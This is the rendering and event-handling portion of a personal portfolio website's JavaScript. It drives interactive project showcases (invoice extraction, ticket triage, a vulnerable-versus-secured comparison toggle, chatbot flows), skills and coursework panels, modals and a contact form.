    if (indexEl) {
      indexEl.innerHTML = keys.map(function (k) {
        var ex = EXHIBITS[k];
        var active = k === state.activeExhibit && state.exhibitViewMode === "stage";
        return '<button type="button" data-select-exhibit="' + k + '" class="exhibit-index-item ' + (active ? "active" : "") + '">' +
          '<div class="flex items-center justify-between gap-2 mb-1">' +
            '<span class="font-mono-tech text-[11px] font-semibold text-[var(--ochre)]">' + ex.code + '</span>' +
            '<span class="font-mono-tech text-[11px] text-[var(--text-muted)]">' + ex.dates + '</span>' +
          '</div>' +
          '<div class="font-display text-2xl font-semibold text-[var(--text-primary)]">' + ex.name + '</div>' +
          '<div class="text-xs text-[var(--text-secondary)] mt-0.5">' + ex.headline + '</div>' +
        '</button>';
      }).join("");
    }

    renderExhibitStage(keys);
  }

  function renderExhibitHeader(ex) {
    var linksHtml = ex.links.map(function (l) {
      return '<a href="' + l.url + '" target="_blank" rel="noopener noreferrer" class="btn-ghost py-1.5 px-3.5 text-xs">' + l.label + ' &#8599;</a>';
    }).join("");
    var stackHtml = ex.stack.map(function (s) { return '<span class="spec-chip">' + s + '</span>'; }).join("");
    var noteHtml = ex.warning
      ? '<div class="p-3 rounded-xl bg-[var(--coral-soft)] border border-[var(--coral)]/30 text-xs text-[var(--coral)]"><strong>Safety Notice:</strong> ' + ex.warning + '</div>'
      : ex.note
        ? '<div class="note-banner"><strong>Scope Note:</strong> ' + ex.note + '</div>'
        : "";

    return '<div class="space-y-4">' +
      '<div class="flex flex-wrap items-center justify-between gap-2">' +
        '<div class="flex items-center gap-2"><span class="font-mono-tech text-xs font-semibold text-[var(--ochre)]">' + ex.code + ' · ' + ex.dates + '</span><span class="badge-pill ' + ex.statusClass + '">' + ex.status + '</span></div>' +
        '<div class="flex flex-wrap gap-2">' + linksHtml + '</div>' +
      '</div>' +
      '<div>' +
        '<h3 class="font-display text-3xl font-semibold text-[var(--text-primary)]">' + ex.name + ' &mdash; ' + ex.headline + '</h3>' +
        '<p class="text-sm text-[var(--text-secondary)] leading-relaxed mt-2">' + ex.summary + '</p>' +
      '</div>' +
      noteHtml +
      '<div class="flex flex-wrap gap-1.5">' + stackHtml + '</div>' +
    '</div>';
  }

  function renderExhibitInteractive(key) {
    if (key === "due") {
      var invs = state.due.invoices;
      var out = 0, over = 0, paid = 0;
      invs.forEach(function (i) {
        if (i.status === "paid") paid += i.amount;
        else if (i.status === "overdue") { over += i.amount; out += i.amount; }
        else out += i.amount;
      });
      var filtered = invs.filter(function (i) { return state.due.filter === "all" ? true : i.status === state.due.filter; });
      var sel = invs.find(function (i) { return i.id === state.due.selectedId; }) || invs[0];
      var jsonPreview = sel ? JSON.stringify({
        model: "gpt-4o-mini",
        source: sel.source,
        extracted: { invoice_number: sel.id, vendor: sel.vendor, due_date: sel.dueDate, amount: sel.amount, currency: sel.currency, status: sel.status }
      }, null, 2) : "";

      return '<div class="pt-5 border-t border-[var(--border)] space-y-4">' +
        '<div class="note-banner"><strong>Sample-Data Walkthrough:</strong> Uses local browser sample invoices to illustrate Due’s FastAPI + SQLite dashboard and <code class="font-mono-tech">gpt-4o-mini</code> extraction format.</div>' +
        '<div class="flex flex-wrap items-center justify-between gap-2">' +
          '<div class="flex flex-wrap gap-1.5">' +
            ["all", "pending", "overdue", "paid"].map(function (f) {
              return '<button type="button" data-due-filter="' + f + '" class="pill-control ' + (state.due.filter === f ? "active" : "") + '">' + f.toUpperCase() + '</button>';
            }).join("") +
          '</div>' +
          '<div class="flex flex-wrap gap-2">' +
            '<button type="button" data-due-add="Gmail OAuth 2.0" class="btn-brass py-1.5 px-3 text-xs">+ Simulate Gmail PDF</button>' +
            '<button type="button" data-due-add="Direct PDF Upload" class="pill-control">+ Simulate PDF Drop</button>' +
          '</div>' +
        '</div>' +
        '<div class="grid grid-cols-3 gap-3">' +
          '<div class="exhibit-inset p-3"><div class="text-[11px] text-[var(--text-muted)]">Sample Outstanding</div><div class="font-mono-tech font-semibold text-base mt-0.5">$' + out.toFixed(2) + '</div></div>' +
          '<div class="exhibit-inset p-3"><div class="text-[11px] text-[var(--text-muted)]">Sample Overdue</div><div class="font-mono-tech font-semibold text-base text-[var(--coral)] mt-0.5">$' + over.toFixed(2) + '</div></div>' +
          '<div class="exhibit-inset p-3"><div class="text-[11px] text-[var(--text-muted)]">Sample Paid</div><div class="font-mono-tech font-semibold text-base text-[var(--mint)] mt-0.5">$' + paid.toFixed(2) + '</div></div>' +
        '</div>' +
        '<div class="grid grid-cols-1 xl:grid-cols-12 gap-4">' +
          '<div class="xl:col-span-7 exhibit-inset overflow-x-auto"><table class="w-full text-left border-collapse text-xs"><thead><tr class="border-b border-[var(--border)] text-[10px] text-[var(--text-muted)] uppercase"><th class="p-2.5">Invoice</th><th class="p-2.5">Vendor</th><th class="p-2.5 text-right">Amount</th><th class="p-2.5 text-center">Status</th><th class="p-2.5 text-right">Action</th></tr></thead><tbody>' +
            filtered.map(function (i) {
              var bCls = i.status === "paid" ? "badge-mint" : i.status === "overdue" ? "badge-coral" : "badge-ochre";
              return '<tr data-due-row="' + i.id + '" class="cursor-pointer border-b border-[var(--border)] last:border-b-0 ' + (i.id === state.due.selectedId ? "bg-[var(--ochre-soft)]/50" : "") + '">' +
                '<td class="p-2.5 font-mono-tech font-semibold text-[var(--ochre)]">' + i.id + '</td>' +
                '<td class="p-2.5">' + i.vendor + '</td>' +
                '<td class="p-2.5 font-mono-tech text-right">$' + i.amount.toFixed(2) + '</td>' +
                '<td class="p-2.5 text-center"><span class="badge-pill ' + bCls + '">' + i.status + '</span></td>' +
                '<td class="p-2.5 text-right"><button type="button" data-due-toggle="' + i.id + '" class="pill-control py-1 px-2 min-h-0 text-[11px]">' + (i.status === "paid" ? "Pending" : "Paid") + '</button></td>' +
              '</tr>';
            }).join("") +
          '</tbody></table></div>' +
          '<pre class="xl:col-span-5 terminal-frame p-3.5 font-mono-tech text-[11px] leading-relaxed overflow-x-auto m-0">' + jsonPreview + '</pre>' +
        '</div>' +
      '</div>';
    }

    if (key === "asts") {
      var tk = ASTS_TICKETS[state.astsTicket] || ASTS_TICKETS[0];
      return '<div class="pt-5 border-t border-[var(--border)] space-y-4">' +
        '<div class="flex flex-wrap gap-2">' +
          ASTS_TICKETS.map(function (t, idx) {
            return '<button type="button" data-asts-idx="' + idx + '" class="pill-control ' + (idx === state.astsTicket ? "active" : "") + '">' + t.id + ': ' + t.subject + '</button>';
          }).join("") +
        '</div>' +
        '<div class="grid grid-cols-1 md:grid-cols-3 gap-3">' +
          '<div class="exhibit-inset p-4 space-y-1.5"><div class="font-mono-tech text-[11px] text-[var(--cobalt)] font-semibold">01 // TRIAGE</div><p class="text-xs text-[var(--text-secondary)] m-0 leading-relaxed">' + tk.triage + '</p></div>' +
          '<div class="exhibit-inset p-4 space-y-1.5"><div class="font-mono-tech text-[11px] text-[var(--ochre)] font-semibold">02 // SPECIALIST (policies.json)</div><p class="text-xs text-[var(--text-primary)] m-0 leading-relaxed">' + tk.specialist + '</p></div>' +
          '<div class="exhibit-inset p-4 space-y-1.5"><div class="font-mono-tech text-[11px] text-[var(--mint)] font-semibold">03 // CRITIC &amp; DRAFT</div><p class="text-xs text-[var(--text-secondary)] m-0 leading-relaxed">' + tk.critic + '</p></div>' +
        '</div>' +
      '</div>';
    }

    if (key === "visiospark") {
      var isVuln = state.visioMode === "vulnerable";
      return '<div class="pt-5 border-t border-[var(--border)] space-y-4">' +
        '<div class="flex flex-wrap items-center justify-between gap-2">' +
          '<span class="text-xs font-semibold text-[var(--text-secondary)]">Compare Vulnerable vs. Remediated Portal</span>' +
          '<div class="flex gap-1.5">' +
            '<button type="button" data-visio-mode="fixed" class="pill-control ' + (!isVuln ? "active" : "") + '">Secured Build</button>' +
            '<button type="button" data-visio-mode="vulnerable" class="pill-control ' + (isVuln ? "active" : "") + '">Vulnerable Build</button>' +
          '</div>' +
        '</div>' +
        '<div class="space-y-2">' +
          VISIO_ITEMS.map(function (v) {
            return '<div class="exhibit-inset p-3.5 flex flex-col sm:flex-row sm:items-center justify-between gap-2">' +
              '<div><span class="font-mono-tech text-xs font-semibold text-[var(--ochre)] mr-2">' + v.id + '</span><strong class="text-sm text-[var(--text-primary)]">' + v.name + '</strong><p class="text-xs text-[var(--text-secondary)] mt-0.5 mb-0">' + (isVuln ? v.vuln : v.fix) + '</p></div>' +
              '<span class="badge-pill shrink-0 ' + (isVuln ? "badge-coral" : "badge-mint") + '">' + (isVuln ? "Vulnerable" : "Remediated") + '</span>' +
            '</div>';
          }).join("") +
        '</div>' +
      '</div>';
    }

    if (key === "aivenchy") {
      var fl = AIVENCHY_FLOWS[state.aivenchyScenario] || AIVENCHY_FLOWS.missed_call;
      return '<div class="pt-5 border-t border-[var(--border)] space-y-4">' +
        '<div class="note-banner"><strong>Illustrative Workflow Walkthrough:</strong> Anonymized conversation sequence showing missed-call recovery, booking availability checks, and human escalation.</div>' +
        '<div class="flex flex-wrap gap-1.5">' +
          '<button type="button" data-aiv-scen="missed_call" class="pill-control ' + (state.aivenchyScenario === "missed_call" ? "active" : "") + '">Missed Call Recovery</button>' +
          '<button type="button" data-aiv-scen="booking" class="pill-control ' + (state.aivenchyScenario === "booking" ? "active" : "") + '">Appointment Booking</button>' +
          '<button type="button" data-aiv-scen="handoff" class="pill-control ' + (state.aivenchyScenario === "handoff" ? "active" : "") + '">Human Handoff</button>' +
        '</div>' +
        '<div class="grid grid-cols-1 md:grid-cols-12 gap-4">' +
          '<div class="md:col-span-5 space-y-2">' +
            fl.steps.map(function (s, idx) {
              return '<div class="exhibit-inset p-3 text-xs flex items-center gap-2.5"><span class="badge-pill badge-mint font-mono-tech">0' + (idx + 1) + '</span><span>' + s + '</span></div>';
            }).join("") +
          '</div>' +
          '<div class="md:col-span-7 exhibit-inset p-4 space-y-2.5">' +
            fl.chat.map(function (c) {
              if (c.who === "sys") return '<div class="text-[11px] font-mono-tech text-[var(--ochre)] border-l-2 border-[var(--ochre)] pl-2.5">' + c.text + '</div>';
              return '<div class="p-2.5 rounded-xl text-xs ' + (c.who === "user" ? "bg-[var(--bg-surface)] ml-6 border border-[var(--border)]" : "bg-[var(--cobalt-soft)] mr-6") + '">' + c.text + '</div>';
            }).join("") +
          '</div>' +
        '</div>' +
      '</div>';
    }

    if (key === "leadflow") {
      var st = LEADFLOW_STEPS[state.leadflowStep] || LEADFLOW_STEPS[0];
      return '<div class="pt-5 border-t border-[var(--border)] space-y-4">' +
        '<div class="flex flex-wrap gap-1.5">' +
          LEADFLOW_STEPS.map(function (s, idx) {
            return '<button type="button" data-lf-step="' + idx + '" class="pill-control ' + (idx === state.leadflowStep ? "active" : "") + '">' + s.step + ' · ' + s.title + '</button>';
          }).join("") +
        '</div>' +
        '<div class="exhibit-inset p-4 space-y-1">' +
          '<div class="font-mono-tech text-xs text-[var(--ochre)] font-semibold">Step ' + st.step + ' — ' + st.title + '</div>' +
          '<p class="text-sm text-[var(--text-secondary)] m-0">' + st.detail + '</p>' +
        '</div>' +
      '</div>';
    }

    return "";
  }

  function renderExhibitStage(visibleKeys) {
    var stageEl = document.getElementById("exhibit-stage-container");
    if (!stageEl) return;

    var viewBtn = document.getElementById("btn-exhibit-view-mode");
    if (viewBtn) {
      viewBtn.textContent = state.exhibitViewMode === "stage" ? "View All Exhibits" : "Focused Stage View";
    }

    var indexCol = document.getElementById("exhibit-index-col");
    if (indexCol) {
      indexCol.classList.toggle("hidden", state.exhibitViewMode === "all");
    }
    stageEl.classList.toggle("lg:col-span-8", state.exhibitViewMode === "stage");
    stageEl.classList.toggle("lg:col-span-12", state.exhibitViewMode === "all");

    if (state.exhibitViewMode === "all") {
      stageEl.innerHTML = visibleKeys.map(function (k) {
        return '<div class="exhibit-panel p-6 sm:p-8 space-y-4">' + renderExhibitHeader(EXHIBITS[k]) + renderExhibitInteractive(k) + '</div>';
      }).join("");
    } else {
      var ex = EXHIBITS[state.activeExhibit];
      if (!ex) return;
      stageEl.innerHTML = '<div class="exhibit-panel p-6 sm:p-8 space-y-5">' + renderExhibitHeader(ex) + renderExhibitInteractive(state.activeExhibit) + '</div>';
    }
  }

  // -------------------------------------------------------------------------
  // 6. SKILLS & COURSEWORK
  // -------------------------------------------------------------------------
  function renderSkills() {
    document.querySelectorAll("[data-skill-tier]").forEach(function (b) {
      b.classList.toggle("active", b.getAttribute("data-skill-tier") === state.skillsFilter);
    });
    var container = document.getElementById("skills-grid");
    if (!container) return;
    var list = SKILLS.filter(function (s) {
      return state.skillsFilter === "all" ? true : s.tier.toLowerCase() === state.skillsFilter;
    });
    container.innerHTML = list.map(function (s) {
      var bCls = s.tier === "Primary" ? "badge-ochre" : "badge-cobalt";
      return '<div class="exhibit-panel p-5 flex flex-col justify-between gap-4">' +
        '<div class="space-y-2">' +
          '<div class="flex items-center justify-between gap-2"><h3 class="font-display text-2xl font-semibold m-0">' + s.group + '</h3><span class="badge-pill ' + bCls + '">' + s.tier + '</span></div>' +
          '<p class="text-sm text-[var(--text-primary)] font-medium m-0 leading-relaxed">' + s.items + '</p>' +
        '</div>' +
        '<div class="pt-3 border-t border-[var(--border)] flex flex-wrap gap-1.5">' +
          s.projects.map(function (p) { return '<span class="spec-chip">' + p + '</span>'; }).join("") +
        '</div>' +
      '</div>';
    }).join("");
  }

  function renderCoursework() {
    var tabs = document.getElementById("coursework-tabs");
    var detail = document.getElementById("coursework-detail");
    if (!tabs || !detail) return;
    tabs.innerHTML = COURSEWORK.map(function (c, i) {
      return '<button type="button" data-course-idx="' + i + '" class="pill-control ' + (i === state.courseIndex ? "active" : "") + '">' + c.title + '</button>';
    }).join("");
    var sel = COURSEWORK[state.courseIndex] || COURSEWORK[0];
    detail.innerHTML =
      '<div class="font-mono-tech text-xs text-[var(--ochre)] font-semibold mb-1">' + sel.code + ' &bull; APPLIED TO PORTFOLIO WORK</div>' +
      '<h4 class="font-display text-2xl font-semibold mb-1.5">' + sel.title + '</h4>' +
      '<p class="text-sm text-[var(--text-secondary)] m-0 leading-relaxed">' + sel.desc + '</p>';
  }

  // -------------------------------------------------------------------------
  // 7. MODALS & EVENTS
  // -------------------------------------------------------------------------
  var prevFocus = null;
  function openModal(id) {
    var m = document.getElementById(id);
    if (!m) return;
    prevFocus = document.activeElement;
    m.classList.remove("hidden");
    var focusEl = m.querySelector("button, a, input, textarea");
    if (focusEl) focusEl.focus();
  }
  function closeAllModals() {
    document.querySelectorAll(".modal-backdrop").forEach(function (m) { m.classList.add("hidden"); });
    if (prevFocus && typeof prevFocus.focus === "function") {
      prevFocus.focus();
      prevFocus = null;
    }
  }

  function bindEvents() {
    document.querySelectorAll("[data-action='toggle-theme']").forEach(function (b) {
      b.addEventListener("click", function () { applyTheme(state.theme === "nocturne" ? "parchment" : "nocturne", true); });
    });

    // Mobile Menu
    var mobBtn = document.getElementById("btn-mobile-menu");
    var mobDrawer = document.getElementById("mobile-nav-drawer");
    if (mobBtn && mobDrawer) {
      mobBtn.addEventListener("click", function () {
        state.mobileMenuOpen = !state.mobileMenuOpen;
        mobDrawer.classList.toggle("hidden", !state.mobileMenuOpen);
        mobBtn.setAttribute("aria-expanded", String(state.mobileMenuOpen));
      });
      mobDrawer.querySelectorAll("a, button").forEach(function (el) {
        el.addEventListener("click", function () {
          state.mobileMenuOpen = false;
          mobDrawer.classList.add("hidden");
          mobBtn.setAttribute("aria-expanded", "false");
        });
      });
    }

    // Delegated click handler for dynamic content
    document.addEventListener("click", function (e) {
      var t = e.target;

      var constBtn = t.closest("[data-constellation]");
      if (constBtn) { state.constellationGroup = constBtn.getAttribute("data-constellation"); renderConstellation(); return; }

      var jumpBtn = t.closest("[data-jump-anchor]");
      if (jumpBtn) {
        var exh = jumpBtn.getAttribute("data-jump-exhibit");
        var anc = jumpBtn.getAttribute("data-jump-anchor");
        if (exh) { state.exhibitFilter = "all"; state.activeExhibit = exh; renderExhibitIndex(); }
        var target = document.querySelector(anc);
        if (target) target.scrollIntoView({ behavior: "smooth" });
        return;
      }

      var bsTab = t.closest("[data-bs-tab]");
      if (bsTab) { state.blacksmithTab = bsTab.getAttribute("data-bs-tab"); renderBlackSmithChapter(); return; }

      var bsSt = t.closest("[data-bs-stage]");
      if (bsSt) { state.blacksmithStage = bsSt.getAttribute("data-bs-stage"); renderBlackSmithStage(); return; }

      var bsAp = t.closest("[data-bs-approve]");
      if (bsAp) { state.approvalDecision = bsAp.getAttribute("data-bs-approve"); renderApprovalResult(); return; }

      var bsSc = t.closest("[data-bs-scenario]");
      if (bsSc) {
        state.bsSim.scenario = bsSc.getAttribute("data-bs-scenario");
        document.querySelectorAll("[data-bs-scenario]").forEach(function (b) { b.classList.toggle("active", b.getAttribute("data-bs-scenario") === state.bsSim.scenario); });
        renderBsSimulator();
        return;
      }

      var exFilter = t.closest("[data-exhibit-filter]");
      if (exFilter) { state.exhibitFilter = exFilter.getAttribute("data-exhibit-filter"); renderExhibitIndex(); return; }

      var exSel = t.closest("[data-select-exhibit]");
      if (exSel) { state.activeExhibit = exSel.getAttribute("data-select-exhibit"); state.exhibitViewMode = "stage"; renderExhibitIndex(); return; }

      var dueF = t.closest("[data-due-filter]");
      if (dueF) { state.due.filter = dueF.getAttribute("data-due-filter"); renderExhibitIndex(); return; }

      var dueAdd = t.closest("[data-due-add]");
      if (dueAdd) {
        var src = dueAdd.getAttribute("data-due-add");
        var smp = SAMPLE_NEW_INVOICES[state.due.sampleIndex % SAMPLE_NEW_INVOICES.length];
        state.due.sampleIndex += 1;
        var ni = { id: "INV-2026-" + Math.floor(100 + Math.random() * 899), vendor: smp.vendor, date: smp.date, dueDate: smp.dueDate, amount: smp.amount, currency: smp.currency, status: smp.status, source: src, notes: smp.notes };
        state.due.invoices.unshift(ni);
        state.due.selectedId = ni.id;
        renderExhibitIndex();
        showToast("Simulated " + ni.id + " via " + src, "SAMPLE");
        return;
      }

      var dueTog = t.closest("[data-due-toggle]");
      if (dueTog) {
        e.stopPropagation();
        var id = dueTog.getAttribute("data-due-toggle");
        var inv = state.due.invoices.find(function (x) { return x.id === id; });
        if (inv) { inv.status = inv.status === "paid" ? "pending" : "paid"; state.due.selectedId = inv.id; renderExhibitIndex(); }
        return;
      }

      var dueRow = t.closest("[data-due-row]");
      if (dueRow) { state.due.selectedId = dueRow.getAttribute("data-due-row"); renderExhibitIndex(); return; }

      var astsBtn = t.closest("[data-asts-idx]");
      if (astsBtn) { state.astsTicket = parseInt(astsBtn.getAttribute("data-asts-idx"), 10) || 0; renderExhibitIndex(); return; }

      var visioBtn = t.closest("[data-visio-mode]");
      if (visioBtn) { state.visioMode = visioBtn.getAttribute("data-visio-mode"); renderExhibitIndex(); return; }

      var aivBtn = t.closest("[data-aiv-scen]");
      if (aivBtn) { state.aivenchyScenario = aivBtn.getAttribute("data-aiv-scen"); renderExhibitIndex(); return; }

      var lfBtn = t.closest("[data-lf-step]");
      if (lfBtn) { state.leadflowStep = parseInt(lfBtn.getAttribute("data-lf-step"), 10) || 0; renderExhibitIndex(); return; }

      var skBtn = t.closest("[data-skill-tier]");
      if (skBtn) { state.skillsFilter = skBtn.getAttribute("data-skill-tier"); renderSkills(); return; }

      var cwBtn = t.closest("[data-course-idx]");
      if (cwBtn) { state.courseIndex = parseInt(cwBtn.getAttribute("data-course-idx"), 10) || 0; renderCoursework(); return; }

      var cpBtn = t.closest("[data-copy]");
      if (cpBtn) { copyText(cpBtn.getAttribute("data-copy"), cpBtn.getAttribute("data-copy-label") || "Text"); return; }

      var openBtn = t.closest("[data-open-modal]");
      if (openBtn) { openModal(openBtn.getAttribute("data-open-modal")); return; }

      var closeBtn = t.closest("[data-close-modal]");
      if (closeBtn) { closeAllModals(); return; }

      var cmdBtn = t.closest("[data-cmd-action]");
      if (cmdBtn) {
        var act = cmdBtn.getAttribute("data-cmd-action");
        closeAllModals();
        if (act === "toggle-theme") applyTheme(state.theme === "nocturne" ? "parchment" : "nocturne", true);
        else if (act === "open-cv") openModal("modal-cv-inspector");
        else if (act === "copy-email") copyText("muhammadoliyamazhar@gmail.com", "Email");
        else if (act && act.indexOf("#") === 0) { document.querySelector(act)?.scrollIntoView({ behavior: "smooth" }); }
        return;
      }
    });

    // Simulator Controls
    ["read_query", "state_mutation", "external_api", "irreversible_op"].forEach(function (k) {
      var sl = document.getElementById("slider-" + k);
      if (sl) sl.addEventListener("input", function (e) { state.bsSim.vectorB[k] = parseFloat(e.target.value); renderBsSimulator(); });
    });

    var dBtn = document.getElementById("btn-toggle-dfloor");
    if (dBtn) dBtn.addEventListener("click", function () { state.bsSim.dFloorLocked = !state.bsSim.dFloorLocked; renderBsSimulator(); });

    var stepBtn = document.getElementById("btn-step-optimiser");
    if (stepBtn) {
      stepBtn.addEventListener("click", function () {
        state.bsSim.optimiserStep += 1;
        var tgt = { normal: [0.24, 0.52, 0.65, 0.88], edge: [0.28, 0.58, 0.72, 0.90], adversarial: [0.30, 0.68, 0.82, 0.94], failure: [0.25, 0.62, 0.76, 0.92] }[state.bsSim.scenario];
        ["read_query", "state_mutation", "external_api", "irreversible_op"].forEach(function (k, i) {
          state.bsSim.vectorB[k] = Number(Math.min(0.98, Math.max(0.10, state.bsSim.vectorB[k] + (tgt[i] - state.bsSim.vectorB[k]) * 0.55)).toFixed(2));
        });
        state.bsSim.dFloorLocked = true;
        renderBsSimulator();
        showToast("Simulated step #" + state.bsSim.optimiserStep + " (illustrative)", "SIMULATOR");
      });
    }

    var rstBtn = document.getElementById("btn-reset-blacksmith");
    if (rstBtn) {
      rstBtn.addEventListener("click", function () {
        state.bsSim.optimiserStep = 0;
        state.bsSim.dFloorLocked = true;
        state.bsSim.vectorB = { read_query: 0.22, state_mutation: 0.54, external_api: 0.68, irreversible_op: 0.82 };
        renderBsSimulator();
      });
    }

    var viewModeBtn = document.getElementById("btn-exhibit-view-mode");
    if (viewModeBtn) {
      viewModeBtn.addEventListener("click", function () {
        state.exhibitViewMode = state.exhibitViewMode === "stage" ? "all" : "stage";
        renderExhibitIndex();
      });
    }

    document.querySelectorAll(".modal-backdrop").forEach(function (b) {
      b.addEventListener("click", function (e) { if (e.target === b) closeAllModals(); });
    });

    document.addEventListener("keydown", function (e) {
      if ((e.metaKey || e.ctrlKey) && e.key.toLowerCase() === "k") {
        e.preventDefault();
        var cmd = document.getElementById("modal-command-palette");
        if (cmd) { if (cmd.classList.contains("hidden")) openModal("modal-command-palette"); else closeAllModals(); }
      } else if (e.key === "Escape") {
        closeAllModals();
      }
    });

    var printBtn = document.getElementById("btn-print-updated-cv");
    if (printBtn) printBtn.addEventListener("click", function () { window.print(); });

    var form = document.getElementById("direct-dispatch-form");
    if (form) {
      form.addEventListener("submit", function (e) {
        e.preventDefault();
        var name = (document.getElementById("inquiry-name")?.value || "").trim() || "Prospective Collaborator";
        var topic = document.getElementById("inquiry-topic")?.value || "Portfolio Inquiry";
        var msg = (document.getElementById("inquiry-message")?.value || "").trim() || "Hi Muhammad Oliya, I read your resume and portfolio and would like to connect.";
        copyText("To: muhammadoliyamazhar@gmail.com | Subject: " + topic + "\n\n" + msg, "Email Draft");
        window.open("mailto:muhammadoliyamazhar@gmail.com?subject=" + encodeURIComponent("[Portfolio] " + topic + " — " + name) + "&body=" + encodeURIComponent(msg), "_blank", "noopener,noreferrer");
      });
    }
  }

  function init() {
    try {
      var saved = localStorage.getItem("oliya_exhibition_theme");
      if (saved === "parchment") applyTheme("parchment", false);
      else applyTheme("nocturne", false);
    } catch (e) {
      applyTheme("nocturne", false);
    }

    updateClock();
    setInterval(updateClock, 15000);
    setupChiaroscuroCursor();
    setupScrollEffects();

    renderConstellation();
    renderBlackSmithChapter();
    renderBlackSmithStage();
    renderApprovalResult();
    renderBsSimulator();
    renderExhibitIndex();
    renderSkills();
    renderCoursework();
    bindEvents();
  }

  if (document.readyState === "loading") document.addEventListener("DOMContentLoaded", init);
  else init();
})();
